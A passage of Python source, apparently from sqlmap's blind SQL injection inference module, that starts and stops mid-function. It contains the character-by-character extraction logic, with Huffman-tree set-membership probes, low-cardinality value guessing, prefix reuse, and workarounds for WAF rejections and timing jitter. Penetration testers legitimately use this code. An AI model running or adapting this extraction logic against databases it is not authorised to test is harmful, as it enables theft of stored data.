        elif confFirstChar is not None and (isinstance(confFirstChar, int) or (hasattr(confFirstChar, "isdigit") and confFirstChar.isdigit())):
            firstChar = (int(confFirstChar) - 1) * digits + len(prefix)
        elif hasattr(firstChar, "isdigit") and firstChar.isdigit() or isinstance(firstChar, int):
            firstChar = (int(firstChar) - 1) * (digits if conf.hexConvert else 1) + len(prefix)
        else:
            firstChar = 0

        if re.search(r"(?i)(\b|CHAR_)(LENGTH|LEN|COUNT)\(", expression):
            lastChar = 0
        elif confLastChar is not None and (isinstance(confLastChar, int) or (hasattr(confLastChar, "isdigit") and confLastChar.isdigit())):
            lastChar = int(confLastChar) * digits + len(prefix)
        elif hasattr(lastChar, "isdigit") and lastChar.isdigit() or isinstance(lastChar, int):
            lastChar = int(lastChar) * (digits if conf.hexConvert else 1) + len(prefix)
        else:
            lastChar = 0

        if Backend.getDbms():
            _, _, _, _, _, _, fieldToCastStr, _ = agent.getFields(expression)
            nulledCastedField = agent.nullAndCastField(fieldToCastStr)
            expressionReplaced = agent.replaceField(expression, fieldToCastStr, nulledCastedField)
            expressionUnescaped = unescaper.escape(expressionReplaced)
        else:
            expressionReplaced = expression
            expressionUnescaped = unescaper.escape(expression)

        # Note: reduced expression can't be used in comparisons of whole values
        if expression != hashDBKey and " FROM " in hashDBKey.upper():
            fieldToCastStr = agent.getFields(hashDBKey)[6]
            wholeUnescaped = unescaper.escape(agent.replaceField(hashDBKey, fieldToCastStr, agent.nullAndCastField(fieldToCastStr)))
        else:
            wholeUnescaped = expressionUnescaped

        # Row-independent key for this column (pagination offset masked), grouping all of a column's
        # rows for low-cardinality guessing and for its own per-column online Huffman model.
        columnKey = normalizedExpression(expression) if dump else None

        # Whole-value equality shortcuts (low-card guess, litmus) compare a hex-DECODED value against a
        # HEX()-wrapped expression -> always miss; skip them when hex-encoding (--hex / --binary-fields).
        hexEncoded = bool(conf.hexConvert or kb.binaryField)

        # Low-cardinality whole-value guessing: when the distinct values already seen for this column are
        # few (<= LOW_CARDINALITY_THRESHOLD), confirm the current cell by equality against each of them
        # (one request on a hit) before per-character extraction - a large win on the enum/flag/status/
        # category/type columns that dominate real tables. Self-verifying (a wrong candidate simply fails).
        # Especially valuable for TIME-BASED blind: a hit confirms the whole value in a single delayed
        # request instead of ~7 delays/char x N chars. The repetition gate below ensures it only ever fires
        # on genuinely low-cardinality columns, so unique identifier names never pay a wasted probe/delay.
        if columnKey is not None and not partialValue and not hexEncoded and not rangeLimited:
            # Snapshot the shared cache under the lock (value-parallel workers may mutate it concurrently).
            with kb.locks.prediction:
                seen = dict(kb.lowCardCache.get(columnKey) or ())
            # Arm only once SOME value has repeated (max count >= 2): that is the proof the column is
            # low-cardinality, so an all-unique column (primary key, hash, free text) never spends a probe.
            # Once armed, try at most LOW_CARDINALITY_MAX_GUESSES candidates (most frequent first), so a
            # column that trips the threshold with many near-unique values wastes only a bounded number of
            # probes. A wrong guess costs one probe (self-verifying); a right one confirms the whole value.
            if seen and len(seen) <= LOW_CARDINALITY_THRESHOLD and max(seen.values()) >= 2:
                for candidate in sorted(seen, key=lambda value: -seen[value])[:LOW_CARDINALITY_MAX_GUESSES]:
                    matchCondition = valueMatchCondition(wholeUnescaped, candidate)
                    if matchCondition is None:   # non-ASCII: no reliable whole-value equality, extract per-char
                        continue
                    forgedQuery = agent.suffixQuery(agent.prefixQuery(getTechniqueData().vector.replace(INFERENCE_MARKER, matchCondition)))
                    hit = Request.queryPage(agent.payload(newValue=forgedQuery), timeBasedCompare=timeBasedCompare, raise404=False)
                    incrementCounter(getTechnique())
                    if hit and timeBasedCompare:
                        # A single time-based boolean is noisy; confirm the whole-value hit with a
                        # not-equals check (validateChar spirit) before trusting it, so timing jitter can
                        # never ship a wrong low-cardinality value. Still ~2 delayed requests/value vs the
                        # ~7-delays/char x N of full extraction.
                        notEqualsQuery = agent.suffixQuery(agent.prefixQuery(getTechniqueData().vector.replace(INFERENCE_MARKER, "NOT(%s)" % matchCondition)))
                        hit = not Request.queryPage(agent.payload(newValue=notEqualsQuery), timeBasedCompare=timeBasedCompare, raise404=False)
                        incrementCounter(getTechnique())
                    if hit and kb.trueAnswers >= ORACLE_TRUE_STREAK and not _checkOracle(timeBasedCompare):
                        break
                    if hit:
                        threadData.lowCardHit = True
                        finalValue = candidate
                        raise _LowCardHit()

        # Model driving the Huffman set-membership tree. Name enumeration keys on the enumeration context
        # and is seeded with the fingerprinted back-end's identifier prior, so the tree predicts a name
        # from the first character (structured, low-entropy identifiers). A data dump uses a PER-COLUMN
        # hierarchical context-mixing model (order-0..DUMP_CONTEXT_ORDER): each column learns its own
        # character distribution and conditionally refines it from recent-character contexts with
        # Dirichlet smoothing, so narrow alphabets (hex/uuid, digits, dates) and structured values
        # (emails, URLs) both approach their conditional entropy without a cold-start penalty (unseen
        # contexts back off to the unigram prior).
        if kb.partRun in NAME_PREDICTION_CONTEXTS:
            huffmanKey, huffmanOrder = kb.partRun, NAME_MARKOV_ORDER
            huffmanPrior = getHuffmanPrior(NAME_MARKOV_ORDER, CATALOG_IDENTIFIERS_PRIOR_PEAK, Backend.getIdentifiedDbms())
        else:
            huffmanKey = columnKey
            huffmanOrder = DUMP_CONTEXT_ORDER if columnKey is not None else 0
            huffmanPrior = None

        if isinstance(length, six.string_types) and isDigit(length) or isinstance(length, int):
            length = int(length)
        else:
            length = None

        if length == 0:
            return 0, ""

        if length and (lastChar > 0 or firstChar > 0):
            length = min(length, lastChar or length) - firstChar

        if length and length > MAX_BISECTION_LENGTH:
            length = None

        # LZ-style cross-row prefix reuse (single-threaded boolean data dumps): if recent values of
        # this column share a repeated prefix (URL base, date framing, ...), confirm it for the current
        # cell with one hex-exact SQL substring probe and copy it instead of spending requests per
        # character. A miss costs one probe (and DUMP_LZ_MAX_MISSES of them in a row switch it off for
        # the column, e.g. where hex representations never match); correctness is unchanged
        if (dump and not timeBasedCompare and columnKey is not None and not partialValue and not hexEncoded
                and charsetType is None and not confFirstChar and not confLastChar and not firstChar and not lastChar
                and (conf.threads or 1) == 1 and not conf.direct and not kb.multiThreadMode
                and kb.get("partRun") not in NAME_PREDICTION_CONTEXTS and not conf.get("multiBit")
                and not kb.data.processChar and getTechniqueData() is not None and Backend.getIdentifiedDbms()):
            with kb.locks.prediction:
                recentValues = list((kb.dumpMatch.get("values") or {}).get(columnKey) or ())
                misses = kb.dumpMatch.setdefault("misses", {})
            if recentValues and misses.get(columnKey, 0) < DUMP_LZ_MAX_MISSES:
                cellLength = length if isinstance(length, int) else None
                prefixCandidate = _lzPrefixCandidate(recentValues, cellLength)
                if prefixCandidate:
                    condition = _lzMatchCondition(expressionUnescaped, 1, len(prefixCandidate), prefixCandidate)
                    if _probeLzCondition(condition, timeBasedCompare):
                        misses[columnKey] = 0
                        partialValue = prefixCandidate
                        firstChar = len(prefixCandidate)
                        if cellLength is not None:
                            length = cellLength - firstChar
                    else:
                        misses[columnKey] = misses.get(columnKey, 0) + 1

        showEta = conf.eta and isinstance(length, int)

        if kb.bruteMode:
            numThreads = 1
        else:
            numThreads = min(conf.threads or 0, length or 0) or 1

        if showEta:
            progress = ProgressBar(maxValue=length)

        if numThreads > 1:
            if not timeBasedCompare or kb.forceThreads:
                debugMsg = "starting %d thread%s" % (numThreads, ("s" if numThreads > 1 else ""))
                logger.debug(debugMsg)
            else:
                numThreads = 1

        if conf.threads == 1 and not timeBasedCompare:
            warnMsg = "running in a single-thread mode. Please consider "
            warnMsg += "usage of option '--threads' for faster data retrieval"
            singleTimeWarnMessage(warnMsg)

        if conf.verbose in (1, 2) and not any((showEta, conf.api, kb.bruteMode)):
            if isinstance(length, int) and numThreads > 1:
                dataToStdout("[%s] [INFO] retrieved: %s" % (time.strftime("%X"), "_" * min(length, conf.progressWidth)))
                dataToStdout("\r[%s] [INFO] retrieved: " % time.strftime("%X"))
            else:
                dataToStdout("\r[%s] [INFO] retrieved: %s" % (time.strftime("%X"), filterControlChars(partialValue) if numThreads == 1 else ""))
        elif conf.api and partialValue and numThreads == 1 and not showEta:
            dataToStdout(filterControlChars(partialValue))

        def tryHint(idx):
            with kb.locks.hint:
                hintValue = kb.hintValue

            if payload is not None and len(hintValue or "") > 0 and len(hintValue) >= idx:
                if "'%s'" % CHAR_INFERENCE_MARK in payload:
                    posValue = hintValue[idx - 1]
                else:
                    posValue = ord(hintValue[idx - 1])

                markingValue = "'%s'" % CHAR_INFERENCE_MARK
                unescapedCharValue = unescaper.escape("'%s'" % decodeIntToUnicode(posValue))
                forgedPayload = replaceInferenceOperator(agent.extractPayload(payload) or "", INFERENCE_EQUALS_CHAR)
                forgedPayload = forgedPayload.replace(markingValue, unescapedCharValue)
                forgedPayload = safeStringFormat(forgedPayload, (expressionUnescaped, idx, posValue))
                result = Request.queryPage(agent.replacePayload(payload, forgedPayload), timeBasedCompare=timeBasedCompare, raise404=False)
                incrementCounter(getTechnique())

                if result:
                    return hintValue[idx - 1]

            with kb.locks.hint:
                kb.hintValue = ""

            return None

        def validateChar(idx, value):
            """
            Used in inference - in time-based SQLi if original and retrieved value are not equal there will be a deliberate delay
            """

            threadData = getCurrentThreadData()

            validationPayload = replaceInferenceOperator(payload, INFERENCE_NOT_EQUALS_CHAR) if PAYLOAD_DELIMITER in payload else payload

            if "'%s'" % CHAR_INFERENCE_MARK not in payload:
                forgedPayload = safeStringFormat(validationPayload, (expressionUnescaped, idx, value))
            else:
                # e.g.: ... > '%c' -> ... > ORD(..)
                markingValue = "'%s'" % CHAR_INFERENCE_MARK
                unescapedCharValue = unescaper.escape("'%s'" % decodeIntToUnicode(value))
                forgedPayload = validationPayload.replace(markingValue, unescapedCharValue)
                forgedPayload = safeStringFormat(forgedPayload, (expressionUnescaped, idx))

            def _check():
                result = not Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)

                if result and getTechniqueData() is not None:
                    trueCode, falseCode = getTechniqueData().trueCode, getTechniqueData().falseCode
                    if timeBasedCompare:
                        if trueCode:
                            result = threadData.lastCode == trueCode
                            if not result:
                                warnMsg = "HTTP code '%s' detected in validation phase differs from expected '%s'" % (threadData.lastCode, trueCode)
                                singleTimeWarnMessage(warnMsg)
                    # A boolean validation confirmed under an UNEXPECTED HTTP code (a transient 5xx/403/429/..
                    # landing on the validation request itself) is not trustworthy - fail it so the character is
                    # re-extracted, riding out the blip. On a clean target every code is true/false -> no-op.
                    elif threadData.lastCode is not None and any((trueCode, falseCode)) and threadData.lastCode not in (trueCode, falseCode):
                        result = False
                        singleTimeWarnMessage("unexpected HTTP code '%s' during validation phase, re-extracting the value" % threadData.lastCode)

                incrementCounter(getTechnique())
                return result

            # Adaptive majority vote: once jitter has been observed this run a single re-check can itself
            # be corrupted, so confirm the character by best-of-3 independent re-checks. Confidence-gated
            # -> exact no-op (single check) on a clean run or before any jitter is seen.
            if kb.get("jitterSeen"):
                votes = [_check() for _ in xrange(3)]
                return votes.count(True) >= 2

            return _check()

        charOperand = _charInferenceOperand(payload)
        matchState = {"ptr": None, "length": 0, "position": None}

        def matchPredict():
            """
            PAQ-style match model over the values retrieved so far in this dump (separated by "\\0"): returns
            the ordinal that followed the most recent earlier occurrence of the current context (0 meaning
            end-of-string), following that occurrence for as long as it keeps predicting right (copies like
            a username inside an email, repeated addresses, dictionary words). None if there is nothing.
            """

            history = kb.dumpMatch["history"]
            ptr, length = matchState["ptr"], matchState["length"]

            if ptr is not None and matchState["position"] == len(partialValue) - 1 and ptr < len(history) and history[ptr] == partialValue[-1]:
                ptr, length = ptr + 1, length + 1
            else:
                context = ("".join(history[-DUMP_MATCH_ORDER:]) + partialValue)[-DUMP_MATCH_ORDER:]
                ptr, length = kb.dumpMatch["table"].get(context), 0

            matchState.update(ptr=ptr, length=length, position=len(partialValue))

            try:
                ordinal = ord(history[ptr]) if ptr is not None else None
            except IndexError:  # history was reset in the meantime
                ordinal = None

            return ordinal if ordinal is not None and ordinal < 128 else None

        def learnMatch(predicted, actual):
            if predicted is not None:
                accuracyKey = (columnKey, min(matchState["length"], 12))
                with kb.locks.prediction:
                    hits, tries = kb.dumpMatch["accuracy"].get(accuracyKey, (1, 2))
                    kb.dumpMatch["accuracy"][accuracyKey] = (hits + (actual == predicted), tries + 1)

        def endPayload(idx):
            if charOperand is not None:
                return _charEndPayload(payload, charOperand, expressionUnescaped, idx)
            else:
                return safeStringFormat(payload, (expressionUnescaped, idx, 0))

        def queryMembership(forgedPayload):
            """
            Note: Huffman retrieval has no per-character validation, hence a transient response resembling neither
            of (boolean) models (e.g. login page of a single node behind the load balancer) has to be repeated
            """

            for i in xrange(2 * MAX_REVALIDATION_STEPS):
                if i == MAX_REVALIDATION_STEPS:
                    _checkOracle(timeBasedCompare)  # Note: waiting for the target to recover, if required

                result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)
                incrementCounter(getTechnique())

                if timeBasedCompare or kb.nullConnection or not _resemblesNeitherModel(getCurrentThreadData().lastPage):
                    break
            else:
                kb.trueTemplate = kb.falseTemplate = None   # Note: models are not representative (e.g. dynamic page)

            if kb.trueAnswers >= ORACLE_TRUE_STREAK:
                if not _checkOracle(timeBasedCompare):
                    recovered.append(True)  # Note: everything retrieved in the meantime could be junk
                elif length is None:
                    incrementCounter(getTechnique())
                    if Request.queryPage(endPayload(UNREACHABLE_POSITION), timeBasedCompare=timeBasedCompare, raise404=False):
                        raise _FailingQuery()   # Note: response to the query itself (e.g. DBMS error) looks like TRUE

            return result

        def endProbe(idx):
            """
            Returns whether there is a character at the given position ('>0' with the classic template,
            i.e. length >= idx for the '%c' character-comparison templates)
            """

            return queryMembership(endPayload(idx))

        def huffmanChar(idx):
            """
            Adaptive retrieval of a single character using set-membership ("... IN (...)")
            questions driven by a Huffman tree built from an online frequency model of the data
            retrieved so far (used by default for blind table dumps; '--no-huffman' disables it).
            The expected number of requests approaches the
            data's entropy (fewer on text/hex), while uniform/binary data yields a balanced tree
            (i.e. no penalty versus the classic bisection).

            Correctness does NOT depend on the (shared, racily updated) model: the tree is a
            decision tree over the whole 0..127 range plus a dedicated ESCAPE leaf. At every node
            the child that does NOT contain ESCAPE is the one tested, so any value outside 0..127
            (e.g. multi-byte/Unicode) fails every membership test, lands on ESCAPE and is handed
            back to the classic bisection. Returns the character, or None to fall back.
            """
            ESCAPE = -1
            model = kb.huffmanModel.setdefault(huffmanKey, {})
            threadData = getCurrentThreadData()

            # Next-character weights P(next | last huffmanOrder chars) from this retrieval's own online
            # model plus, for name enumeration, the shipped identifier prior (so the tree is warm from the
            # first character); order 0 collapses to the classic single-context adaptive model. Retrieval
            # is correct regardless of the weights (the tree spans the whole range plus an ESCAPE leaf), so
            # the model - even raced under threads - only ever affects speed, never the returned value.
            contextMix = huffmanPrior is None and huffmanOrder > 0
            context = partialValue[-huffmanOrder:] if huffmanOrder > 0 else ""

            if contextMix:
                weights = {}
                leaves = contextMixLeaves(model, huffmanOrder, partialValue)
                contextsToUpdate = [""] + [partialValue[-span:] for span in xrange(1, min(huffmanOrder, len(partialValue)) + 1)]
            else:
                weights = contextWeights(model, huffmanPrior, huffmanOrder, partialValue)
                leaves = [weights.get(_, 0) + HUFFMAN_PRIOR_WEIGHTS.get(_, 1) for _ in xrange(128)]
                contextsToUpdate = [context]

            predicted = None

            # Sequential dump retrieval only. End-of-string hazard: probability that the value ends at this
            # position given that it reached it, from the column's length histogram (fixed-length values like
            # hashes/dates end in ~1 request instead of the deep, never-learned 0 leaf). Match model: favor
            # the character predicted by matchPredict() as much as it has proven right for this column.
            if columnKey is not None and numThreads == 1:
                predicted = matchPredict()
                if predicted is not None:
                    accuracyKey = (columnKey, min(matchState["length"], 12))
                    with kb.locks.prediction:
                        hits, tries = kb.dumpMatch["accuracy"].get(accuracyKey, (1, 2))
                    probability = float(hits) / tries
                    leaves[predicted] = max(leaves[predicted], probability / (1 - probability) * (sum(leaves) - leaves[predicted]))

                position = len(partialValue)
                with kb.locks.prediction:
                    lengths = dict(kb.dumpLengths.get(columnKey) or ())
                atLeast = sum(count for length_, count in lengths.items() if length_ >= position)
                if atLeast:
                    hazard = (lengths.get(position, 0) + 0.1) / (atLeast + 0.2)
                    leaves[0] = max(hazard / (1 - hazard) * (sum(leaves) - leaves[0]), 0.001)

                    # A likely end is asked directly ('>0' is false both for 0 and for the NULL that e.g. Microsoft
                    # SQL Server and Oracle return past the end, which no "IN (...)" can match). At a hazard of
                    # 1/2 or more this costs the same as the 0 leaf at the root of the tree
                    if hazard >= 0.5:
                        if not endProbe(idx):
                            learnMatch(predicted, 0)
                            return None
                        leaves[0] = 0

            escape = max(weights.get(ESCAPE, 0), 1)

            # Back-end returning NULL past the end: the 0 leaf can never match, so its (end-of-string) weight
            # goes to the escape leaf, which is then told apart from a non-ASCII character by a single '>0'
            if kb.huffmanNullEnd:
                escape, leaves[0] = escape + leaves[0], 0

            heap = []
            for ordinal in xrange(128):
                heapq.heappush(heap, (leaves[ordinal], ordinal, (ordinal,)))
            heapq.heappush(heap, (escape, 128, (ESCAPE,)))

            counter = 129
            while len(heap) > 1:
                w1, _, n1 = heapq.heappop(heap)
                w2, _, n2 = heapq.heappop(heap)
                heapq.heappush(heap, (w1 + w2, counter, (n1, n2)))
                counter += 1
            node = heap[0][2]

            def _concrete(n):
                if len(n) == 1:
                    return [] if n[0] == ESCAPE else [n[0]]
                return _concrete(n[0]) + _concrete(n[1])

            def _hasEscape(n):
                return n[0] == ESCAPE if len(n) == 1 else (_hasEscape(n[0]) or _hasEscape(n[1]))

            template = None if charOperand is not None else payload.replace("%s%s" % (INFERENCE_GREATER_CHAR, "%d"), " IN (%s)", 1)

            while len(node) == 2:
                left, right = node

                if _hasEscape(left):
                    testNode, otherNode = right, left
                elif _hasEscape(right):
                    testNode, otherNode = left, right
                else:
                    leftLeaves, rightLeaves = _concrete(left), _concrete(right)
                    testNode, otherNode = (left, right) if len(leftLeaves) <= len(rightLeaves) else (right, left)

                testSet = _concrete(testNode)
                if charOperand is not None:
                    forgedPayload = _charMembershipPayload(payload, charOperand, testSet, expressionUnescaped, idx)
                else:
                    setExpr = ','.join(str(_) for _ in testSet)
                    forgedPayload = safeStringFormat(template, (expressionUnescaped, idx, setExpr))
                result = queryMembership(forgedPayload)

                # Guard against target-side length limits / WAFs that reject the (potentially long)
                # "IN (...)" list: an HTTP error code that is not the technique's own true/false code means
                # this membership query was rejected (e.g. 414 URI Too Long, 413, 400, 403), so the walk
                # cannot be trusted. Abandon it and hand the character to the classic short-query ('>' / '=')
                # bisection, which re-extracts and validates it; the escape counter in getChar() latches
                # Huffman off (kb.disableHuffman) if the rejection keeps happening. Gated on >= 400 so a
                # normal content-based (200/200) response never trips it.
                if not timeBasedCompare and threadData.lastCode is not None and threadData.lastCode >= 400 and (getTechniqueData() is None or threadData.lastCode not in (getTechniqueData().falseCode, getTechniqueData().trueCode)):
                    return _HUFFMAN_FALLBACK

                node = testNode if result else otherNode

            value = node[0]

            if value == ESCAPE:
                # Past-the-end NULL (e.g. Microsoft SQL Server, Oracle) fails every membership test too; one
                # '>0' tells it apart from a genuine non-ASCII character (saving the whole fallback bisection)
                if numThreads == 1 and not endProbe(idx):
                    kb.huffmanNullEnd = True
                    learnMatch(predicted, 0)
                    return None

                learnMatch(predicted, value)

                with kb.locks.prediction:
                    for updateContext in contextsToUpdate:
                        model.setdefault(updateContext, {})[ESCAPE] = model.setdefault(updateContext, {}).get(ESCAPE, 0) + 1
                return _HUFFMAN_FALLBACK

            learnMatch(predicted, value)

            if value == 0:
                # ORD(MID(..)) of an empty (past end-of-string) character is 0; mirror the classic
                # bisection and signal end-of-string (do NOT pollute the model with the sentinel).
                return None

            # One-time safety validation: cross-check the first set-membership result with a short
            # equality probe. Unlike the long IN() lists, a single '=N' comparison cannot be
            # truncated/mangled by a parameter-length limit or a WAF, so it is a trustworthy oracle.
            # If it disagrees, the IN() channel is unreliable here: latch the technique off so the
            # classic '>' bisection takes over for the rest of the run (graceful fallback).
            if not kb.huffmanValidated:
                if charOperand is not None:
                    verifyPayload = _charMembershipPayload(payload, charOperand, [value], expressionUnescaped, idx)
                else:
                    verifyPayload = safeStringFormat(replaceInferenceOperator(payload, INFERENCE_EQUALS_CHAR), (expressionUnescaped, idx, value))
                verified = queryMembership(verifyPayload)
                if verified:
                    kb.huffmanValidated = True
                else:
                    kb.disableHuffman = True
                    return _HUFFMAN_FALLBACK

            with kb.locks.prediction:
                for updateContext in contextsToUpdate:
                    model.setdefault(updateContext, {})[value] = model.setdefault(updateContext, {}).get(value, 0) + 1
            return decodeIntToUnicode(value)

        def getChar(idx, charTbl=None, continuousOrder=True, expand=charsetType is None, shiftTable=None, retried=None, restricted=False):
            """
            continuousOrder means that distance between each two neighbour's
            numerical values is exactly 1

            restricted means charTbl is a narrowed per-column observed range (time-based only): a character
            landing outside it fails validateChar and is re-extracted over the full charset.
            """

            threadData = getCurrentThreadData()

            result = tryHint(idx)

            if result:
                return result

            # Huffman set-membership applies to boolean-based dumps and name enumeration. It stays off for
            # time-based, where each membership step is timing-noisy and lacks per-character validation
            # (measured to trade accuracy for little/no gain there); time-based relies on plain bisection
            # plus low-cardinality whole-value guessing instead.
            if (not conf.noHuffman and not kb.disableHuffman and (dump or kb.partRun in NAME_PREDICTION_CONTEXTS) and continuousOrder and charsetType is None and not timeBasedCompare
                    and (charOperand is not None or (("%s%s" % (INFERENCE_GREATER_CHAR, "%d")) in payload and ("'%s'" % CHAR_INFERENCE_MARK) not in payload))):
                kb.huffmanProbes = (kb.huffmanProbes or 0) + 1
                result = huffmanChar(idx)
                if result is not _HUFFMAN_FALLBACK:
                    return result
                # huffman declined this character (Unicode/escape, or failed the validation probe).
                # If the set-membership channel keeps escaping it is not paying off here (trimmed/
                # blocked long payloads, or non-ASCII-heavy data) -> latch off so the classic '>'
                # bisection takes over efficiently for the rest of the run.
                kb.huffmanEscapes = (kb.huffmanEscapes or 0) + 1
                if kb.huffmanProbes >= HUFFMAN_PROBE_LIMIT and kb.huffmanEscapes * 2 >= kb.huffmanProbes:
                    kb.disableHuffman = True

                if conf.charset:
                    continuousOrder = False

            if charTbl is None:
                charTbl = type(asciiTbl)(asciiTbl)

            originalTbl = initialTbl = type(charTbl)(charTbl)

            if kb.disableShiftTable:
                shiftTable = None
            elif continuousOrder and shiftTable is None:
                # Used for gradual expanding into unicode charspace (Note: leading value covers MySQL's
                # 4-byte ORD() range for emoji/supplementary-plane, then 3-byte for CJK - see issue #5171)
                shiftTable = [8, 4, 2, 2, 3, 3, 3]

            if "'%s'" % CHAR_INFERENCE_MARK in payload:
                # Note: into a new list, as the given one is shared between the characters
                charTbl = [_ for _ in charTbl if _ not in (ord('\n'), ord('\r'))]

            if not charTbl:
                return None

            elif len(charTbl) == 1:
                forgedPayload = safeStringFormat(replaceInferenceOperator(payload, INFERENCE_EQUALS_CHAR), (expressionUnescaped, idx, charTbl[0]))
                result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)
                incrementCounter(getTechnique())

                if result:
                    return decodeIntToUnicode(charTbl[0])
                else:
                    return None

            maxChar = maxValue = charTbl[-1]
            minValue = charTbl[0]
            firstCheck = False
            lastCheck = False
            unexpectedCode = False
            unexpectedResponse = False

            if continuousOrder:
                while len(charTbl) > 1:
                    position = None

                    if charsetType is None:
                        if not firstCheck:
                            try:
                                try:
                                    lastChar = [_ for _ in threadData.shared.value if _ is not None][-1]
                                except IndexError:
                                    lastChar = None
                                else:
                                    if 'a' <= lastChar <= 'z':
                                        position = charTbl.index(ord('a') - 1)  # 96
                                    elif 'A' <= lastChar <= 'Z':
                                        position = charTbl.index(ord('A') - 1)  # 64
                                    elif '0' <= lastChar <= '9':
                                        position = charTbl.index(ord('0') - 1)  # 47
                            except ValueError:
                                pass
                            finally:
                                firstCheck = True

                        elif not lastCheck and numThreads == 1:  # not usable in multi-threading environment
                            if charTbl[(len(charTbl) >> 1)] < ord(' '):
                                try:
                                    # favorize last char check if current value inclines toward 0
                                    position = charTbl.index(1)
                                except ValueError:
                                    pass
                                finally:
                                    lastCheck = True

                    if position is None:
                        position = (len(charTbl) >> 1)

                    posValue = charTbl[position]
                    falsePayload = None

                    if "'%s'" % CHAR_INFERENCE_MARK not in payload:
                        forgedPayload = safeStringFormat(payload, (expressionUnescaped, idx, posValue))
                        falsePayload = safeStringFormat(payload, (expressionUnescaped, idx, RANDOM_INTEGER_MARKER))
                    else:
                        # e.g.: ... > '%c' -> ... > ORD(..)
                        markingValue = "'%s'" % CHAR_INFERENCE_MARK
                        unescapedCharValue = unescaper.escape("'%s'" % decodeIntToUnicode(posValue))
                        forgedPayload = payload.replace(markingValue, unescapedCharValue)
                        forgedPayload = safeStringFormat(forgedPayload, (expressionUnescaped, idx))
                        falsePayload = safeStringFormat(payload, (expressionUnescaped, idx)).replace(markingValue, NULL)

                    if timeBasedCompare:
                        if kb.responseTimeMode:
                            kb.responseTimePayload = falsePayload
                        else:
                            kb.responseTimePayload = None

                    result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)

                    incrementCounter(getTechnique())

                    if not timeBasedCompare and getTechniqueData() is not None:
                        unexpectedCode |= threadData.lastCode not in (getTechniqueData().falseCode, getTechniqueData().trueCode)
                        if unexpectedCode:
                            if threadData.lastCode is not None:
                                warnMsg = "unexpected HTTP code '%s' detected." % threadData.lastCode
                            else:
                                warnMsg = "unexpected response detected."

                            warnMsg += " Will use (extra) validation step in similar cases"

                            singleTimeWarnMessage(warnMsg)

                        # same-HTTP-code body anomaly (WAF/CDN interstitial, captcha, maintenance, empty
                        # or truncated body) - invisible to the code check above, so re-validate when the
                        # response resembles neither calibrated model
                        elif not unexpectedResponse and not kb.nullConnection and _resemblesNeitherModel(threadData.lastPage):
                            unexpectedResponse = True
                            singleTimeWarnMessage("unexpected response content detected. Will use (extra) validation step in similar cases")

                        if unexpectedCode or unexpectedResponse:
                            kb.jitterSeen = True   # latch: jitter observed -> escalate validateChar to a vote

                    if result:
                        minValue = posValue

                        if not isinstance(charTbl, xrange):
                            charTbl = charTbl[position:]
                        else:
                            # xrange() - extended virtual charset used for memory/space optimization
                            charTbl = xrange(charTbl[position], charTbl[-1] + 1)
                    else:
                        maxValue = posValue

                        if not isinstance(charTbl, xrange):
                            charTbl = charTbl[:position]
                        else:
                            charTbl = xrange(charTbl[0], charTbl[position])

                    if len(charTbl) == 1:
                        if maxValue == 1:
                            # Note: on SAP MaxDB a space is lower than any other character (i.e. same as the end of the value)
                            if charOperand is not None and Backend.isDbms(DBMS.MAXDB):
                                incrementCounter(getTechnique())
                                if Request.queryPage(_charEndPayload(payload, charOperand, expressionUnescaped, idx), timeBasedCompare=timeBasedCompare, raise404=False):
                                    return ' '

                            return None

                        # Going beyond the original charset
                        elif minValue == maxChar:
                            # If the original charTbl was [0,..,127] new one
                            # will be [128,..,(128 << 4) - 1] or from 128 to 2047
                            # and instead of making a HUGE list with all the
                            # elements we use a xrange, which is a virtual
                            # list
                            if expand and shiftTable:
                                # Cap the expansion so its length never exceeds what len() can report
                                # (a run of all-true probes would otherwise overflow on 32-bit builds). Note: the
                                # first item is the (already excluded) lower bound, as everywhere else in the search
                                charTbl = xrange(maxChar, min((maxChar + 1) << shiftTable.pop(), maxChar + MAX_INT))
                                originalTbl = xrange(charTbl[0], charTbl[-1] + 1)
                                maxChar = maxValue = charTbl[-1]
                                minValue = charTbl[0]
                            else:
                                # every probe answered positively - the response model was calibrated on
                                # the bare page while each probe also pays the query's own cost (e.g.
                                # COUNT(*) on a huge table), so re-key it and let it rebuild on the payload
                                if timeBasedCompare and kb.responseTimeMode is None and not conf.disableStats:
                                    kb.responseTimeMode = expression

                                    warnMsg = "all time-based checks for the current value were delayed. "
                                    warnMsg += "Adjusting the expected response time to the cost of the query"
                                    logger.warning(warnMsg)

                                    return getChar(idx, initialTbl, continuousOrder, expand, retried=retried, restricted=restricted)

                                kb.disableShiftTable = True
                                return None
                        else:
                            retVal = minValue + 1

                            if retVal in originalTbl:
                                # Once jitter has been observed this run, confirm EVERY resolved character
                                # (via the best-of-3 vote in validateChar), not only visibly-glitched ones:
                                # a same-HTTP-code junk that resembles a model corrupts a bit INVISIBLY, and a
                                # single-char value (e.g. a boolean --is-dba) has no other char to later trip
                                # detection. Confidence-gated on kb.jitterSeen -> no-op on a clean target.
                                if (timeBasedCompare or unexpectedCode or unexpectedResponse or kb.get("jitterSeen")) and kb.get("timeless") is None and not validateChar(idx, retVal):
                                    if restricted:
                                        # the character fell outside this column's observed range - re-extract
                                        # over the full charset (not timing noise, so no delay increase / retry count)
                                        return getChar(idx, asciiTbl, True, retried=retried)
                                    if not kb.originalTimeDelay:
                                        kb.originalTimeDelay = conf.timeSec

                                    threadData.validationRun = 0
                                    kb.jitterSeen = True   # a needed re-extraction is itself a jitter signal (covers time-based)
                                    # under detected jitter, allow more retries so a transient burst can't exhaust the budget
                                    maxRevalidation = MAX_REVALIDATION_STEPS * 3 if kb.jitterSeen else MAX_REVALIDATION_STEPS
                                    if (retried or 0) < maxRevalidation:
                                        errMsg = "invalid character detected, retrying.."
                                        logger.error(errMsg)

                                        if timeBasedCompare:
                                            if kb.adjustTimeDelay is not ADJUST_TIME_DELAY.DISABLE:
                                                conf.timeSec += 1
                                                warnMsg = "increasing time delay to %d second%s" % (conf.timeSec, 's' if conf.timeSec > 1 else '')
                                                logger.warning(warnMsg)

                                            if kb.adjustTimeDelay is ADJUST_TIME_DELAY.YES:
                                                dbgMsg = "turning off time auto-adjustment mechanism"
                                                logger.debug(dbgMsg)
                                                kb.adjustTimeDelay = ADJUST_TIME_DELAY.NO

                                        # Note: from the initial charset, as falsely positive probes could have expanded the
